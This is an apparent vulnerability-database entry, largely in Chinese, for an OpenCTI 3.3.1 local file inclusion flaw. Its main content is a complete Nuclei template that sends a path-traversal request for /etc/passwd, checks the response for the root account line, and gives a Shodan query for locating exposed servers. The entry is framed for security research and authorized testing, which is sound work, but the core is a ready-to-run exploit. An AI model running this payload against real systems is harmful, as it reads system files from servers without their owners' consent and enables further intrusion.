---
title: 'opencti-lfi: OpenCTI 3.3.1 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: citeum
product: OpenCTI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opencti-lfi.yaml
biupoc_url: https://poc.biu.life/ti/_o-ArNq-MWfCHkhHAUJDO0fP0friXdDSNvEnvNMwOPurvaIN29HIa9mZrsVLopD8kffSDWcvC9KTuYsEbCO7M4eU-BqcdoY
references:
- https://www.exploit-db.com/exploits/48595
- https://github.com/advisories/GHSA-wvqh-8vgx-x89q
- https://app.opencve.io/cve/?vendor=opencti-platform&product=opencti
- https://www.sentinelone.com/vulnerability-database/cve-2020-37041/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opencti-lfi.yaml
---

# opencti-lfi: OpenCTI 3.3.1 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_o-ArNq-MWfCHkhHAUJDO0fP0friXdDSNvEnvNMwOPurvaIN29HIa9mZrsVLopD8kffSDWcvC9KTuYsEbCO7M4eU-BqcdoY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenCTI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenCTI 3.3.1 is vulnerable to local file inclusion.

## PoC

```yaml
id: opencti-lfi

info:
  name: OpenCTI 3.3.1 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: OpenCTI 3.3.1 is vulnerable to local file inclusion.
  reference:
    - https://cxsecurity.com/issue/WLB-2020060078
    - https://github.com/OpenCTI-Platform/opencti/releases/tag/3.3.1
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:citeum:opencti:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"OpenCTI"
    product: opencti
    vendor: citeum
  tags: opencti,lfi,oss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/static/css//../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100afbd77a9b79b81f9a684fbcfed369bb216b7e49cc398970cb32aadb4ffe44deb022100ef2a8134949beaf1360fb07114b05c0dde0bf6b56180d21be98c03ceaa7f9f52:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opencti-lfi-opencti-3-3-1-local-file-inclusion.yaml`](../../pocs/2025/2025_opencti-lfi-opencti-3-3-1-local-file-inclusion.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/48595
- https://github.com/advisories/GHSA-wvqh-8vgx-x89q
- https://app.opencve.io/cve/?vendor=opencti-platform&product=opencti
- https://www.sentinelone.com/vulnerability-database/cve-2020-37041/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opencti-lfi.yaml
